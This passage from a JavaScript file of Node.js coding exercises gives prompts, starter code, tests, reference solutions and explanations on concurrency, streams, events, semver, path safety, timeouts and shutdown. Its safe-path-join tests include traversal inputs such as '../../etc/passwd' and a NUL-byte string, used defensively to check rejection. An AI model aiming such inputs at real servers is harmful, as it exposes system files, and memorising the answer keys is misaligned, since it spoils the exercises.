  async function worker() {
    while (next < items.length) {
      const i = next++;
      results[i] = await fn(items[i], i);
    }
  }
  const workers = Array.from({ length: Math.min(limit, items.length) }, worker);
  await Promise.all(workers);
  return results;
}`,
    explanation: 'Start `limit` workers that each pull the next index from a shared counter until the list is exhausted. Because JS is single-threaded, `next++` is safe, and writing to `results[i]` keeps input order regardless of finish order. Everything started never exceeds `limit`.',
    better: 'This worker-pool shape beats "chunk into batches of N and `Promise.all` each batch", which waits for the slowest item in every batch. In real projects use `p-limit`/`p-map`. Pick the limit from the downstream: DB pool size, API rate limit, open file handles.',
  },
  {
    id: 'node-code-line-splitter',
    topic: 'node', type: 'code', difficulty: 2, lang: 'js',
    title: 'Line splitter across chunks',
    prompt: 'Stream chunks can cut lines anywhere. Write `createLineSplitter()` returning `{ push(chunk), flush() }`. `push(chunk)` takes a string and returns an array of **complete** lines now available (without the `\\n`, and without a trailing `\\r`). The incomplete remainder is kept for the next call. `flush()` returns the leftover as a one-item array, or `[]` if nothing is left.',
    starter: `function createLineSplitter() {
  return {
    push(chunk) {
      // your code
      return chunk.split('\\n');
    },
    flush() {
      return [];
    },
  };
}`,
    tests: [
      { label: 'joins a line split across chunks', expr: `(() => { const s = createLineSplitter(); return [s.push('ab'), s.push('c\\nd'), s.push('e\\n'), s.flush()]; })()`, expected: [[], ['abc'], ['de'], []] },
      { label: 'several lines in one chunk', expr: `createLineSplitter().push('a\\nb\\nc\\n')`, expected: ['a', 'b', 'c'] },
      { label: 'flush returns the unterminated tail', expr: `(() => { const s = createLineSplitter(); s.push('x\\ny'); return s.flush(); })()`, expected: ['y'] },
      { label: 'strips CRLF', expr: `createLineSplitter().push('a\\r\\nb\\r\\n')`, expected: ['a', 'b'] },
    ],
    solution: `function createLineSplitter() {
  let rest = '';
  return {
    push(chunk) {
      const parts = (rest + chunk).split('\\n');
      rest = parts.pop();
      return parts.map((l) => (l.endsWith('\\r') ? l.slice(0, -1) : l));
    },
    flush() {
      const r = rest;
      rest = '';
      return r === '' ? [] : [r];
    },
  };
}`,
    explanation: 'Prepend the saved remainder, split on `\\n`, and keep the **last** piece (which is either empty or an incomplete line) for the next chunk. `flush` emits whatever is left when the stream ends.',
    better: 'This is the core of every Transform that parses text (NDJSON, logs). In real code decode bytes with `new StringDecoder("utf8")` or `TextDecoder` with `{ stream: true }`, otherwise a multi-byte character split across chunks gets corrupted. Or just use `readline` on the stream.',
  },
  {
    id: 'node-code-tiny-emitter',
    topic: 'node', type: 'code', difficulty: 2, lang: 'js',
    title: 'Tiny EventEmitter with once and off',
    prompt: 'Implement `createEmitter()` returning `{ on(name, fn), once(name, fn), off(name, fn), emit(name, ...args) }`. `emit` calls the listeners in registration order with `args` and returns `true` if there was at least one listener, else `false`. A `once` listener runs at most one time. `off(name, fn)` must also remove a `once` listener registered with the same `fn`. Listeners removed during an emit must not stop the current emit from using its snapshot.',
    starter: `function createEmitter() {
  const listeners = {};
  return {
    on(name, fn) { (listeners[name] ??= []).push(fn); },
    once(name, fn) {},
    off(name, fn) {},
    emit(name, ...args) {},
  };
}`,
    tests: [
      { label: 'on, once, off', expr: `(() => { const e = createEmitter(); const log = []; e.once('x', (v) => log.push('once' + v)); const h = (v) => log.push('h' + v); e.on('x', h); const r1 = e.emit('x', 1); e.emit('x', 2); e.off('x', h); const r2 = e.emit('x', 3); return { log, r1, r2 }; })()`, expected: { log: ['once1', 'h1', 'h2'], r1: true, r2: false } },
      { label: 'unknown event returns false', expr: `createEmitter().emit('nope')`, expected: false },
      { label: 'off removes a once listener by its original fn', expr: `(() => { const e = createEmitter(); let n = 0; const f = () => n++; e.once('y', f); e.off('y', f); e.emit('y'); return n; })()`, expected: 0 },
      { label: 'snapshot during emit', expr: `(() => { const e = createEmitter(); const log = []; const b = () => log.push('b'); e.on('z', () => { log.push('a'); e.off('z', b); }); e.on('z', b); e.emit('z'); e.emit('z'); return log; })()`, expected: ['a', 'b', 'a'] },
    ],
    solution: `function createEmitter() {
  const listeners = {};
  const api = {
    on(name, fn) { (listeners[name] ??= []).push(fn); return api; },
    once(name, fn) {
      const wrapper = (...args) => { api.off(name, wrapper); fn(...args); };
      wrapper.listener = fn;
      return api.on(name, wrapper);
    },
    off(name, fn) {
      const list = listeners[name];
      if (!list) return api;
      const i = list.findIndex((l) => l === fn || l.listener === fn);
      if (i !== -1) list.splice(i, 1);
      return api;
    },
    emit(name, ...args) {
      const list = listeners[name];
      if (!list || list.length === 0) return false;
      for (const fn of [...list]) fn(...args);
      return true;
    },
  };
  return api;
}`,
    explanation: '`once` wraps the function so it removes itself before calling; the wrapper stores the original in `.listener` so `off(name, original)` can find it (Node does exactly this). `emit` iterates over a **copy** so listeners added or removed during the emit do not shift the array under the loop.',
    better: 'Whenever a loop calls user callbacks that can mutate the collection, iterate a snapshot. Real `EventEmitter` extras to remember: `error` events throw when unhandled, `prependListener`, `events.once(emitter, name)` returning a promise, and `setMaxListeners`.',
  },
  {
    id: 'node-code-semver-range',
    topic: 'node', type: 'code', difficulty: 3, lang: 'js',
    title: 'Does this version satisfy ^ or ~?',
    prompt: 'Write `satisfies(version, range)` for plain `"x.y.z"` versions (no prerelease tags). `range` is either an exact version, `"~x.y.z"` (same major.minor, patch at or above), or `"^x.y.z"` (npm caret): allows changes that do not modify the left-most non-zero part. So `^1.2.3` is `>=1.2.3 <2.0.0`, `^0.2.3` is `>=0.2.3 <0.3.0`, `^0.0.3` is exactly `0.0.3`.',
    starter: `function satisfies(version, range) {
  // your code
  return version === range.replace(/^[~^]/, '');
}`,
    tests: [
      { label: 'caret on 1.x', expr: `[satisfies('1.9.0', '^1.2.3'), satisfies('1.2.2', '^1.2.3'), satisfies('2.0.0', '^1.2.3')]`, expected: [true, false, false] },
      { label: 'caret on 0.x locks the minor', expr: `[satisfies('0.2.9', '^0.2.3'), satisfies('0.3.0', '^0.2.3')]`, expected: [true, false] },
      { label: 'caret on 0.0.x locks the patch', expr: `[satisfies('0.0.3', '^0.0.3'), satisfies('0.0.4', '^0.0.3')]`, expected: [true, false] },
      { label: 'tilde', expr: `[satisfies('1.2.9', '~1.2.3'), satisfies('1.3.0', '~1.2.3'), satisfies('1.2.2', '~1.2.3')]`, expected: [true, false, false] },
      { label: 'exact and numeric comparison', expr: `[satisfies('1.2.3', '1.2.3'), satisfies('1.2.4', '1.2.3'), satisfies('1.10.0', '^1.9.0')]`, expected: [true, false, true] },
    ],
    solution: `function satisfies(version, range) {
  const parse = (s) => s.split('.').map(Number);
  const cmp = (a, b) => {
    for (let i = 0; i < 3; i++) if (a[i] !== b[i]) return a[i] < b[i] ? -1 : 1;
    return 0;
  };
  const v = parse(version);
  const op = range[0];
  if (op !== '^' && op !== '~') return cmp(v, parse(range)) === 0;
  const lo = parse(range.slice(1));
  let hi;
  if (op === '~') hi = [lo[0], lo[1] + 1, 0];
  else if (lo[0] > 0) hi = [lo[0] + 1, 0, 0];
  else if (lo[1] > 0) hi = [0, lo[1] + 1, 0];
  else hi = [0, 0, lo[2] + 1];
  return cmp(v, lo) >= 0 && cmp(v, hi) < 0;
}`,
    explanation: 'Both operators are a half-open interval `[lo, hi)`. `~` bumps the minor for `hi`. `^` bumps the first non-zero component: major if it is non-zero, else minor, else patch. Compare numerically per component (`1.10.0` is greater than `1.9.0`; string comparison gets this wrong).',
    better: 'Know what ranges mean when reading `package.json`: `^1.2.3` accepts any 1.x feature release, `~1.2.3` only patches, `0.x` caret is tighter. Pre-1.0 packages can break on minors. The lockfile, not the range, decides what is actually installed; in real code use the `semver` package (`semver.satisfies`) and `node:util` has no semver parser.',
  },
  {
    id: 'node-code-safe-join',
    topic: 'node', type: 'code', difficulty: 3, lang: 'js',
    title: 'Safe path join that blocks traversal',
    prompt: 'The sandbox has no `node:path`, so implement it by hand. Write `safeJoin(root, userPath)` where `root` is an absolute POSIX path without a trailing slash (e.g. `"/srv/public"`). Split `userPath` on `/`, ignore empty and `"."` segments (so leading slashes are harmless), let `".."` step up one level, and return the joined absolute path. Return `null` if any step would climb **above** `root`, or if `userPath` contains a NUL character (`\\0`).',
    starter: `function safeJoin(root, userPath) {
  // your code
  return root + '/' + userPath;
}`,
    tests: [
      { label: 'plain nested path', expr: `safeJoin('/srv/public', 'img/a.png')`, expected: '/srv/public/img/a.png' },
      { label: 'dot-dot that stays inside', expr: `safeJoin('/srv/public', 'a/../b.txt')`, expected: '/srv/public/b.txt' },
      { label: 'escape is rejected', expr: `[safeJoin('/srv/public', '../secret'), safeJoin('/srv/public', 'a/../../x'), safeJoin('/srv/public', '../../etc/passwd')]`, expected: [null, null, null] },
      { label: 'leading slash stays inside root', expr: `safeJoin('/srv/public', '/etc/passwd')`, expected: '/srv/public/etc/passwd' },
      { label: 'NUL byte rejected', expr: `safeJoin('/srv/public', 'a\\0b')`, expected: null },
    ],
    solution: `function safeJoin(root, userPath) {
  if (userPath.includes('\\0')) return null;
  const stack = [];
  for (const seg of userPath.split('/')) {
    if (seg === '' || seg === '.') continue;
    if (seg === '..') {
      if (stack.length === 0) return null;
      stack.pop();
    } else {
      stack.push(seg);
    }
  }
  return [root, ...stack].join('/');
}`,
    explanation: 'Normalise the user part with a stack: push normal segments, pop on `..`, and fail if you pop from an empty stack, because that would leave `root`. Joining only after normalisation means the result can never be outside the root. NUL bytes are rejected since they can truncate paths in lower layers.',
    better: 'In real code: `const full = path.resolve(root, userPath); if (full !== root && !full.startsWith(root + path.sep)) reject;`. Include the trailing separator in the check (`/srv/public-evil` starts with `/srv/public`). Decode URL escapes **before** checking, and use `fs.realpath` to defeat symlinks. Or use `res.sendFile(name, { root })`, which does this.',
  },
  {
    id: 'node-code-abort-timeout',
    topic: 'node', type: 'code', difficulty: 3, lang: 'js',
    title: 'Timeout that actually cancels work',
    prompt: 'Write `withAbortTimeout(fn, ms)`. It creates an `AbortController`, calls `fn(signal)`, and returns its promise. If `fn` has not settled after `ms`, abort the controller with `new Error("Timeout")` and reject with **that same error**, even if `fn` ignores the signal. The timer must be cleared when `fn` settles first.\n\nThe sandbox has no `AbortController`, so a tiny stand-in with the same shape is provided in the starter. Use it exactly like the real one.',
    starter: `class AbortController {
  constructor() {
    const handlers = [];
    this.signal = {
      aborted: false,
      reason: undefined,
      addEventListener: (type, fn) => handlers.push(fn),
    };
    this.abort = (reason = new Error('AbortError')) => {
      if (this.signal.aborted) return;
      this.signal.aborted = true;
      this.signal.reason = reason;
      handlers.forEach((fn) => fn());
    };
  }
}

function withAbortTimeout(fn, ms) {
  // your code
  return fn(new AbortController().signal);
}`,
    tests: [
      { label: 'fast call resolves', expr: `await withAbortTimeout(async () => { await sleep(5); return 'ok'; }, 50)`, expected: 'ok' },
      { label: 'cooperative slow call is aborted', expr: `await (async () => { let seen = false; const msg = await withAbortTimeout((signal) => new Promise((res) => { signal.addEventListener('abort', () => { seen = true; }); setTimeout(() => res('done'), 100); }), 20).catch((e) => e.message); return { msg, seen }; })()`, expected: { msg: 'Timeout', seen: true } },
      { label: 'rejects even if fn ignores the signal', expr: `await withAbortTimeout(() => sleep(100).then(() => 'late'), 20).catch((e) => e.message)`, expected: 'Timeout' },
      { label: 'fn rejection passes through', expr: `await withAbortTimeout(async () => { throw new Error('db down'); }, 50).catch((e) => e.message)`, expected: 'db down' },
    ],
    solution: `class AbortController {
  constructor() {
    const handlers = [];
    this.signal = {
      aborted: false,
      reason: undefined,
      addEventListener: (type, fn) => handlers.push(fn),
    };
    this.abort = (reason = new Error('AbortError')) => {
      if (this.signal.aborted) return;
      this.signal.aborted = true;
      this.signal.reason = reason;
      handlers.forEach((fn) => fn());
    };
  }
}

function withAbortTimeout(fn, ms) {
  const ac = new AbortController();
  let timer;
  const timeout = new Promise((_, reject) => {
    timer = setTimeout(() => {
      const err = new Error('Timeout');
      ac.abort(err);
      reject(err);
    }, ms);
  });
  return Promise.race([fn(ac.signal), timeout]).finally(() => clearTimeout(timer));
}`,
    explanation: 'Racing against a timer only stops you **waiting**; calling `abort(err)` additionally tells the underlying operation (fetch, a DB driver, your own loop) to stop doing work. Rejecting with the same error keeps the behaviour consistent even for code that never listens to the signal, and `finally` clears the timer so it cannot keep the process alive.',
    better: 'In real Node you rarely write this: `fetch(url, { signal: AbortSignal.timeout(5000) })` does it (rejecting with a `TimeoutError`), and `AbortSignal.any([userSignal, AbortSignal.timeout(ms)])` combines user cancellation with a deadline. Make your own async APIs accept `{ signal }` and check `signal.throwIfAborted()` between steps.',
  },
  {
    id: 'node-code-backoff-delays',
    topic: 'node', type: 'code', difficulty: 1, lang: 'js',
    title: 'Exponential backoff schedule',
    prompt: 'Write `backoffDelays(retries, base, cap, rand)` returning an array of `retries` delays in ms: attempt `i` (from 0) waits `min(cap, base * 2**i)`. If `rand` (a function returning a number in `[0, 1)`) is given, apply **full jitter**: `Math.floor(rand() * thatDelay)`.',
    starter: `function backoffDelays(retries, base, cap, rand) {
  // your code
  return Array.from({ length: retries }, () => base);
}`,
    tests: [
      { label: 'doubles then caps', expr: `backoffDelays(5, 100, 1000)`, expected: [100, 200, 400, 800, 1000] },
      { label: 'zero retries', expr: `backoffDelays(0, 100, 1000)`, expected: [] },
      { label: 'full jitter', expr: `backoffDelays(5, 100, 1000, () => 0.5)`, expected: [50, 100, 200, 400, 500] },
      { label: 'jitter floors to integers', expr: `backoffDelays(2, 100, 1000, () => 0.999)`, expected: [99, 199] },
    ],
    solution: `function backoffDelays(retries, base, cap, rand) {
  return Array.from({ length: retries }, (_, i) => {
    const delay = Math.min(cap, base * 2 ** i);
    return rand ? Math.floor(rand() * delay) : delay;
  });
}`,
    explanation: 'Delay grows as `base * 2**attempt` so a struggling service gets increasingly more breathing room, and the cap stops the wait from growing without bound. Jitter spreads retries randomly so thousands of clients that failed together do not all retry at the same instant (thundering herd).',
    better: 'Retry only **idempotent** operations and only on retryable errors (network errors, 429, 503), honour `Retry-After`, and set a max total time as well as a max count. Passing `rand` in keeps the function deterministic and testable; in production pass `Math.random`.',
  },

  // ───────────────────────── EXPLAIN ─────────────────────────
  {
    id: 'node-explain-graceful-shutdown',
    topic: 'node', type: 'explain', difficulty: 2,
    title: 'Graceful shutdown on SIGTERM',
    prompt: 'Your Node HTTP service is redeployed several times a day and users sometimes see failed requests during deploys. Explain how to implement a graceful shutdown and why each step matters.',
    keyPoints: [
      'Listen for SIGTERM (and SIGINT): the orchestrator sends SIGTERM first, then SIGKILL after a grace period',
      'Call server.close() to stop accepting new connections while in-flight requests finish; idle keep-alive connections need closing too',
      'Fail the readiness check / deregister first so the load balancer stops routing new traffic',
      'After requests drain, close DB pools, queues and flush logs, then exit with process.exit',
      'Add a hard deadline timer (unref\'d) that forces exit if draining takes too long',
    ],
    modelAnswer: 'On SIGTERM, first mark the instance unready so the load balancer stops sending traffic. Call `server.close()`, which stops new connections and lets in-flight requests complete; since Node 19 it also closes idle keep-alive connections, and `closeAllConnections()` is available for the stragglers. When the close callback fires, shut down dependencies (DB pool, Redis, message consumers), flush logs, and exit. Set a deadline timer slightly below the orchestrator\'s grace period (e.g. 10 s, `.unref()`ed) that forces `process.exit(1)`. Calling `process.exit()` immediately drops live requests, and ignoring the signal means a SIGKILL after the grace period with the same effect.',
    better: 'Test it: start a slow request, send `kill -TERM <pid>`, and verify the response still completes. Keep the handler idempotent (a second signal must not start a second shutdown) and make jobs/workers stop pulling new work before draining.',
  },
  {
    id: 'node-explain-single-thread',
    topic: 'node', type: 'explain', difficulty: 2,
    title: '"Node is single-threaded", really?',
    prompt: 'A teammate says "Node is single-threaded, so it can only do one thing at a time". Explain what is true and false about that, and which parts of Node actually run in parallel.',
    keyPoints: [
      'Your JavaScript runs on one main thread, so a long synchronous task blocks timers, I/O callbacks and every request',
      'Network I/O is non-blocking: the OS notifies the event loop, so thousands of connections can wait concurrently without threads',
      'libuv\'s threadpool (default 4, UV_THREADPOOL_SIZE) runs fs, dns.lookup, zlib and some crypto work in parallel',
      'worker_threads (own V8 isolate, message passing or SharedArrayBuffer) and child processes/cluster give real parallel JS',
      'Concurrency (many things in progress) is not parallelism (many things executing simultaneously)',
    ],
    modelAnswer: 'Node executes JS on a single thread driven by the event loop, so concurrent waiting is cheap but CPU-bound JS blocks everything. That is true. It is false that Node only does one thing at a time: socket I/O is handled by the OS and completes as events, and libuv has a threadpool (4 threads by default) running fs, dns.lookup, zlib and crypto functions in the background. For real parallel JavaScript use `worker_threads` (separate isolates, structured clone messages or shared memory) or multiple processes via `cluster`/containers. So: concurrency yes, JS parallelism only if you opt in, and never run heavy synchronous work on the main thread of a server.',
    better: 'Practical test: a request that does `while(Date.now() < end){}` stalls `/health` too, but one that awaits a 1 s `fetch` does not. Measure loop health with `perf_hooks.monitorEventLoopDelay()`.',
  },
  {
    id: 'node-explain-worker-child-cluster',
    topic: 'node', type: 'explain', difficulty: 3,
    title: 'worker_threads vs child_process vs cluster',
    prompt: 'You must pick between `worker_threads`, `child_process` and `cluster` for three jobs: (a) resizing images on demand, (b) running `ffmpeg`, (c) scaling a stateless API across cores. Explain which you choose for each and the trade-offs.',
    keyPoints: [
      'worker_threads: same process, separate V8 isolate and event loop, cheap to start, can share memory/transfer buffers; good for CPU-bound JS like image or data processing',
      'child_process (spawn/execFile): a separate OS process, can run any program like ffmpeg; isolation and a crash does not take down the parent, but costs more and data goes through pipes/IPC',
      'cluster: forks Node processes that share one listening port; the standard way to use all cores for a stateless server (containers/PM2 give the same)',
      'State cannot be shared in memory across processes, so sessions/caches belong in Redis or a DB',
      'Use a pool (e.g. piscina) instead of spawning a worker per task, and use execFile/spawn with an args array rather than exec with a string',
    ],
    modelAnswer: '(a) Image resizing is CPU-bound JS or native code: use `worker_threads`, ideally through a pool such as piscina so you do not pay startup per request, and transfer `ArrayBuffer`s instead of copying. (b) `ffmpeg` is an external program, so use `child_process.spawn`/`execFile` with an argument array (no shell), stream data via stdio and handle exit codes and timeouts. (c) A stateless API scales with multiple processes: `cluster`, or more simply one process per container behind a load balancer, with state in Redis/DB since processes do not share memory. Workers share a process (cheap, but a native crash can kill it), child processes and cluster workers give isolation at higher memory and IPC cost.',
    better: 'Decision shortcut: **more throughput of I/O requests → more processes; heavy computation inside a request → worker pool; someone else\'s binary → child process.** Always bound pool size to core count, and apply backpressure when the queue grows.',
  },
  {
    id: 'node-explain-latency-spikes',
    topic: 'node', type: 'explain', difficulty: 3,
    title: 'Hunting latency spikes in a Node service',
    prompt: 'p99 latency of a Node API occasionally jumps from 40 ms to 2 s, and CPU looks fine on average. Describe how you would investigate, and the usual causes you would look for.',
    keyPoints: [
      'Measure event loop delay (perf_hooks.monitorEventLoopDelay) to confirm the loop is being blocked rather than the DB or network being slow',
      'Capture a CPU profile (node --cpu-prof, or --inspect with DevTools) and read the flame graph for wide synchronous frames',
      'Typical blockers: huge JSON.parse/stringify, regex backtracking, sync fs/crypto, large loops over big arrays, synchronous logging',
      'Check GC pauses and heap growth (--trace-gc, heap snapshots) for memory pressure',
      'Check threadpool saturation (UV_THREADPOOL_SIZE) and downstream timeouts/connection pool waits',
    ],
    modelAnswer: 'First decide whether the Node process itself is stalled: record `monitorEventLoopDelay()` (or `eventLoopUtilization`) and compare spikes with request latency. If the loop lags, take a CPU profile during the spike (`node --cpu-prof`, or attach DevTools via `--inspect`) and look for wide synchronous frames: big `JSON.parse`, regex backtracking, `*Sync` calls, large array sorts, or sync logging. If the loop is healthy, the time is spent waiting: check `--trace-gc` and heap size for GC pauses, threadpool saturation (4 threads shared by fs/dns/crypto), exhausted DB/HTTP connection pools, and downstream latency using tracing. Fix by moving CPU work to workers, streaming or chunking large payloads, using async APIs, and adding timeouts.',
    better: 'Profile with production-like load, not an idle dev box, and change one thing at a time. A tiny always-on metric (loop delay p99) in your dashboard tells you in one glance whether to look at your code or at the dependencies.',
  },
];
